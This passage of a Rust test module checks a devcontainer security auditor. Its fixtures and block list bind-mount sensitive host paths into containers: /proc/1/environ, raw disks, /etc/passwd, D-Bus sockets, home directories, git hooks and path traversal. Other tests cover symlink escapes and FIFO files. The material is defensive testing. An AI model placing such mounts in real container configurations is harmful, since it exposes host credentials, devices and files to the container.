            r#"{"image":"ubuntu:24.04","mounts":["source=/private/var/run/syslog,target=/tmp/syslog,type=bind"]}"#,
            r#"{"image":"ubuntu:24.04","mounts":["source=/proc/1/environ,target=/tmp/environ,type=bind"]}"#,
            r#"{"image":"ubuntu:24.04","mounts":["source=/sys/fs/cgroup,target=/tmp/cgroup,type=bind"]}"#,
            r#"{"image":"ubuntu:24.04","mounts":["source=/dev/sda,target=/tmp/sda,type=bind"]}"#,
        ];

        for fixture in hard_blocked_fixtures {
            let spec = parse_devcontainer_jsonc(fixture).unwrap();
            for strict in [true, false] {
                let audit = evaluate_devcontainer(&spec, strict);
                assert!(
                    !audit.admitted,
                    "fixture should be hard-blocked (strict={strict}): {fixture}"
                );
                assert!(
                    audit
                        .findings
                        .iter()
                        .any(|f| f.severity == FindingSeverity::Block),
                    "expected Block finding (strict={strict}): {fixture}"
                );
            }
        }
    }

    #[test]
    fn fails_closed_on_unparseable_mounts_and_workspace_mount() {
        let unparseable_fixtures = [
            r#"{"image":"ubuntu:24.04","mounts":[{"type":"bind","target":"/tmp/x"}]}"#,
            r#"{"image":"ubuntu:24.04","mounts":[{"type":"volume","target":"/data"}]}"#,
            r#"{"image":"ubuntu:24.04","mounts":["type=bind,target=/tmp/x"]}"#,
            r#"{"image":"ubuntu:24.04","mounts":[{"source":"","type":"volume","target":"/data"}]}"#,
            r#"{"image":"ubuntu:24.04","workspaceMount":"type=bind,target=/workspace"}"#,
        ];

        for fixture in unparseable_fixtures {
            let spec = parse_devcontainer_jsonc(fixture).unwrap();

            let strict_audit = evaluate_devcontainer(&spec, true);
            assert!(
                !strict_audit.admitted,
                "unparseable mount must be blocked in strict mode: {fixture}"
            );
            assert!(strict_audit
                .findings
                .iter()
                .any(|f| f.severity == FindingSeverity::Block));

            let non_strict_audit = evaluate_devcontainer(&spec, false);
            assert!(
                non_strict_audit.admitted,
                "unparseable mount should warn (not hard-block) in non-strict mode: {fixture}"
            );
            assert!(
                non_strict_audit
                    .findings
                    .iter()
                    .any(|f| f.severity == FindingSeverity::Warn),
                "unparseable mount must not be silently skipped in non-strict mode: {fixture}"
            );
        }
    }

    #[test]
    fn admits_legitimate_workspace_dotfile_and_named_volume_mounts() {
        let safe_fixture = r#"{
            "image": "ubuntu:24.04",
            "workspaceMount": "source=${localWorkspaceFolder},target=/workspace,type=bind",
            "mounts": [
                "source=${localWorkspaceFolder}/src,target=/workspace/src,type=bind",
                "source=${localWorkspaceFolder}/.gitignore,target=/workspace/.gitignore,type=bind",
                "source=${localWorkspaceFolder}/.github/workflows,target=/workspace/.github/workflows,type=bind",
                "source=cargo-cache,target=/usr/local/cargo,type=volume",
                {"source": "node-modules-cache", "target": "/workspace/node_modules", "type": "volume"}
            ]
        }"#;

        let spec = parse_devcontainer_jsonc(safe_fixture).unwrap();
        let audit = evaluate_devcontainer(&spec, true);
        assert!(audit.admitted, "findings: {:?}", audit.findings);
        assert!(audit.findings.is_empty(), "findings: {:?}", audit.findings);
    }

    #[test]
    fn audit_devcontainer_in_repo_rejects_hardened_mount_fixtures() {
        let cases = [
            (
                r#"{"image":"ubuntu:24.04","mounts":["source=${localWorkspaceFolder}/.git/hooks,target=/tmp/hooks,type=bind"]}"#,
                true,
            ),
            (
                r#"{"image":"ubuntu:24.04","mounts":["source=${localWorkspaceFolder}/.git/config,target=/tmp/config,type=bind"]}"#,
                false,
            ),
            (
                r#"{"image":"ubuntu:24.04","mounts":[{"type":"bind","target":"/tmp/x"}]}"#,
                true,
            ),
            (
                r#"{"image":"ubuntu:24.04","workspaceMount":"type=bind,target=/workspace"}"#,
                true,
            ),
            (
                r#"{"image":"ubuntu:24.04","mounts":["source=/run/user/1000/bus,target=/tmp/bus,type=bind","source=/private/etc/passwd,target=/tmp/passwd,type=bind","source=/private/var/run/syslog,target=/tmp/syslog,type=bind"]}"#,
                false,
            ),
        ];

        for (idx, (json, strict)) in cases.into_iter().enumerate() {
            let dir = std::env::temp_dir().join(format!(
                "waylode-devcontainer-audit-test-{}-{idx}",
                std::process::id()
            ));
            let dc_dir = dir.join(".devcontainer");
            std::fs::create_dir_all(&dc_dir).unwrap();
            std::fs::write(dc_dir.join("devcontainer.json"), json).unwrap();

            let audit = audit_devcontainer_in_repo(&dir, strict).unwrap();
            let _ = std::fs::remove_dir_all(&dir);

            assert!(audit.found, "case {idx} should find devcontainer.json");
            assert!(
                !audit.admitted,
                "case {idx} (strict={strict}) should be rejected: {json}"
            );
        }
    }

    #[test]
    fn hard_blocks_normalized_system_subpaths_and_home_roots_even_in_break_glass_mode() {
        let blocked_sources = [
            "${localEnv:HOME}",
            "${localEnv:HOME}/",
            "${localEnv:USERPROFILE}",
            "/Users/alice",
            "/Users/alice/",
            "/Users",
            "/home/alice",
            "/home/alice/",
            "/home",
            "/root",
            "~",
            "~/",
            "/private/etc",
            "/private/etc/hosts",
            "/private/var/run/dbus",
            "//etc/hosts",
            r"\\etc\hosts",
            "/proc/1",
            "/sys/fs",
            "/dev/disk0",
            "/run/user/1000",
        ];

        for source in blocked_sources {
            let escaped = serde_json::to_string(source).unwrap();
            let raw_source = &escaped[1..escaped.len() - 1];
            let mount_entry = format!("source={raw_source},target=/host,type=bind");
            let fixtures = [
                format!(r#"{{"image":"ubuntu:24.04","mounts":["{mount_entry}"]}}"#),
                format!(r#"{{"image":"ubuntu:24.04","workspaceMount":"{mount_entry}"}}"#),
                format!(r#"{{"image":"ubuntu:24.04","runArgs":["-v","{raw_source}:/host"]}}"#),
            ];

            for fixture in &fixtures {
                let spec = parse_devcontainer_jsonc(fixture).unwrap();
                let audit = evaluate_devcontainer(&spec, false);
                assert!(
                    !audit.admitted,
                    "break-glass mode must still reject {source} in fixture: {fixture}"
                );
                assert!(
                    audit
                        .findings
                        .iter()
                        .any(|f| f.severity == FindingSeverity::Block),
                    "expected Block finding for {source} in fixture: {fixture}, got {:?}",
                    audit.findings
                );
            }

            let temp = tempfile::tempdir().unwrap();
            let devcontainer_dir = temp.path().join(".devcontainer");
            std::fs::create_dir_all(&devcontainer_dir).unwrap();
            std::fs::write(devcontainer_dir.join("devcontainer.json"), &fixtures[0]).unwrap();
            let repo_audit = audit_devcontainer_in_repo(temp.path(), false).unwrap();
            assert!(repo_audit.found);
            assert!(
                !repo_audit.admitted,
                "audit_devcontainer_in_repo(false) must reject {source}"
            );
            assert!(
                repo_audit
                    .findings
                    .iter()
                    .any(|f| f.severity == FindingSeverity::Block),
                "expected Block finding from audit_devcontainer_in_repo for {source}"
            );
        }
    }

    #[test]
    fn preserves_safe_mounts_and_non_strict_project_subdirs_while_blocking_traversal() {
        // Safe workspace mounts and named volumes remain admitted even in strict mode.
        let safe_fixtures = [
            r#"{"image":"ubuntu:24.04","workspaceMount":"source=${localWorkspaceFolder},target=/workspace,type=bind"}"#,
            r#"{"image":"ubuntu:24.04","mounts":["source=${localWorkspaceFolder}/subdir,target=/sub,type=bind"]}"#,
            r#"{"image":"ubuntu:24.04","mounts":["source=${containerWorkspaceFolder}/cache,target=/cache,type=bind"]}"#,
            r#"{"image":"ubuntu:24.04","mounts":["source=cargo-cache,target=/usr/local/cargo,type=volume"]}"#,
        ];
        for fixture in safe_fixtures {
            let spec = parse_devcontainer_jsonc(fixture).unwrap();
            let audit = evaluate_devcontainer(&spec, true);
            assert!(
                audit.admitted,
                "safe fixture should be admitted in strict mode: {fixture}, findings: {:?}",
                audit.findings
            );
        }

        // Arbitrary project subdirectories under user home warn (admitted) in break-glass mode,
        // and block in strict mode.
        let project_subdirs = [
            r#"{"image":"ubuntu:24.04","mounts":["source=/Users/alice/projects/repo,target=/repo,type=bind"]}"#,
            r#"{"image":"ubuntu:24.04","mounts":["source=/home/alice/work/repo,target=/repo,type=bind"]}"#,
        ];
        for fixture in project_subdirs {
            let spec = parse_devcontainer_jsonc(fixture).unwrap();
            let break_glass = evaluate_devcontainer(&spec, false);
            assert!(
                break_glass.admitted,
                "project subdir should be admitted in break-glass mode: {fixture}, findings: {:?}",
                break_glass.findings
            );
            assert!(
                break_glass
                    .findings
                    .iter()
                    .any(|f| f.severity == FindingSeverity::Warn),
                "project subdir should emit Warn in break-glass mode: {fixture}"
            );

            let strict = evaluate_devcontainer(&spec, true);
            assert!(
                !strict.admitted,
                "project subdir should be blocked in strict mode: {fixture}"
            );
        }

        // Traversal remains hard-blocked even in break-glass mode.
        let traversal = parse_devcontainer_jsonc(
            r#"{"image":"ubuntu:24.04","mounts":["source=${localWorkspaceFolder}/../secrets,target=/secrets,type=bind"]}"#,
        )
        .unwrap();
        let traversal_audit = evaluate_devcontainer(&traversal, false);
        assert!(!traversal_audit.admitted);
        assert!(traversal_audit
            .findings
            .iter()
            .any(|f| f.severity == FindingSeverity::Block));
    }

    #[test]
    fn audits_normal_in_repo_devcontainer_and_handles_absent_config() {
        let dir = tempfile::tempdir().unwrap();
        let repo = dir.path();

        // Repository without devcontainer config returns found=false, admitted=true.
        let empty = audit_devcontainer_in_repo(repo, true).unwrap();
        assert!(!empty.found);
        assert!(empty.admitted);
        assert!(empty.path.is_none());
        assert!(empty.findings.is_empty());

        // Fallback `.devcontainer.json` in repo root works.
        std::fs::write(
            repo.join(".devcontainer.json"),
            r#"{ "image": "mcr.microsoft.com/devcontainers/base:ubuntu" }"#,
        )
        .unwrap();
        let root_audit = audit_devcontainer_in_repo(repo, true).unwrap();
        assert!(root_audit.found);
        assert!(root_audit.admitted);
        assert_eq!(
            root_audit.safe_image.as_deref(),
            Some("mcr.microsoft.com/devcontainers/base:ubuntu")
        );

        // `.devcontainer/devcontainer.json` takes precedence over `.devcontainer.json`.
        std::fs::create_dir_all(repo.join(".devcontainer")).unwrap();
        std::fs::write(
            repo.join(".devcontainer").join("devcontainer.json"),
            r#"{ "image": "mcr.microsoft.com/devcontainers/rust:1" }"#,
        )
        .unwrap();
        let nested_audit = audit_devcontainer_in_repo(repo, true).unwrap();
        assert!(nested_audit.found);
        assert!(nested_audit.admitted);
        assert_eq!(
            nested_audit.safe_image.as_deref(),
            Some("mcr.microsoft.com/devcontainers/rust:1")
        );
    }

    #[cfg(unix)]
    #[test]
    fn rejects_symlink_escape_at_devcontainer_file_dir_and_root_json() {
        use std::os::unix::fs::symlink;

        let outer = tempfile::tempdir().unwrap();
        let outside = outer.path().join("outside");
        std::fs::create_dir_all(&outside).unwrap();
        let canary_json = r#"{"canary_secret_key":"inert-canary-value","image":"canary-image"}"#;
        let outside_canary = outside.join("canary.json");
        std::fs::write(&outside_canary, canary_json).unwrap();
        std::fs::write(outside.join("devcontainer.json"), canary_json).unwrap();

        let assert_fails_closed = |label: &str, res: Result<DevcontainerAudit, String>| {
            let err = res.expect_err(&format!("{label} must fail closed"));
            assert!(
                !err.contains("canary_secret_key")
                    && !err.contains("canary-image")
                    && !err.contains("inert-canary-value"),
                "{label} leaked outside content in error: {err}"
            );
        };

        // 1. Symlinked `.devcontainer/devcontainer.json` -> outside/canary.json
        let repo_file_link = outer.path().join("repo-file-link");
        std::fs::create_dir_all(repo_file_link.join(".devcontainer")).unwrap();
        symlink(
            &outside_canary,
            repo_file_link
                .join(".devcontainer")
                .join("devcontainer.json"),
        )
        .unwrap();
        assert_fails_closed(
            "symlinked .devcontainer/devcontainer.json",
            audit_devcontainer_in_repo(&repo_file_link, true),
        );

        // 2. Symlinked `.devcontainer` directory -> outside/
        let repo_dir_link = outer.path().join("repo-dir-link");
        std::fs::create_dir_all(&repo_dir_link).unwrap();
        symlink(&outside, repo_dir_link.join(".devcontainer")).unwrap();
        assert_fails_closed(
            "symlinked .devcontainer directory",
            audit_devcontainer_in_repo(&repo_dir_link, true),
        );

        // 3. Symlinked `.devcontainer.json` -> outside/canary.json
        let repo_root_link = outer.path().join("repo-root-link");
        std::fs::create_dir_all(&repo_root_link).unwrap();
        symlink(&outside_canary, repo_root_link.join(".devcontainer.json")).unwrap();
        assert_fails_closed(
            "symlinked .devcontainer.json",
            audit_devcontainer_in_repo(&repo_root_link, true),
        );
    }

    #[cfg(unix)]
    #[test]
    fn rejects_dangling_symlinks_cleanly_without_falling_through() {
        use std::os::unix::fs::symlink;

        let outer = tempfile::tempdir().unwrap();
        let nonexistent_target = outer
            .path()
            .join("missing-host-secret-dir")
            .join("secret.json");

        // Dangling `.devcontainer` symlink must fail closed rather than falling through to `.devcontainer.json`.
        let repo_dangling_dir = outer.path().join("repo-dangling-dir");
        std::fs::create_dir_all(&repo_dangling_dir).unwrap();
        std::fs::write(
            repo_dangling_dir.join(".devcontainer.json"),
            r#"{ "image": "ubuntu:24.04" }"#,
        )
        .unwrap();
        symlink(&nonexistent_target, repo_dangling_dir.join(".devcontainer")).unwrap();
        let err = audit_devcontainer_in_repo(&repo_dangling_dir, true)
            .expect_err("dangling .devcontainer symlink must fail closed");
        assert!(
            !err.contains("missing-host-secret-dir"),
            "error must not leak symlink target: {err}"
        );

        // Dangling `.devcontainer/devcontainer.json` symlink must also fail closed cleanly.
        let repo_dangling_file = outer.path().join("repo-dangling-file");
        std::fs::create_dir_all(repo_dangling_file.join(".devcontainer")).unwrap();
        std::fs::write(
            repo_dangling_file.join(".devcontainer.json"),
            r#"{ "image": "ubuntu:24.04" }"#,
        )
        .unwrap();
        symlink(
            &nonexistent_target,
            repo_dangling_file
                .join(".devcontainer")
                .join("devcontainer.json"),
        )
        .unwrap();
        let err = audit_devcontainer_in_repo(&repo_dangling_file, true)
            .expect_err("dangling .devcontainer/devcontainer.json symlink must fail closed");
        assert!(
            !err.contains("missing-host-secret-dir"),
            "error must not leak symlink target: {err}"
        );
    }

    #[cfg(unix)]
    #[test]
    fn rejects_non_regular_fifo_without_blocking() {
        use std::ffi::CString;
        use std::os::unix::ffi::OsStrExt;

        let dir = tempfile::tempdir().unwrap();
        let devcontainer_dir = dir.path().join(".devcontainer");
        std::fs::create_dir_all(&devcontainer_dir).unwrap();
        let fifo_path = devcontainer_dir.join("devcontainer.json");
        let c_path = CString::new(fifo_path.as_os_str().as_bytes()).unwrap();
        // SAFETY: valid NUL-terminated path passed to mkfifo.
        assert_eq!(unsafe { libc::mkfifo(c_path.as_ptr(), 0o600) }, 0);

        let err = audit_devcontainer_in_repo(dir.path(), true)
            .expect_err("FIFO devcontainer.json must be rejected as non-regular");
        assert!(
            err.contains("not a regular file"),
            "unexpected error for FIFO: {err}"
        );
    }
}
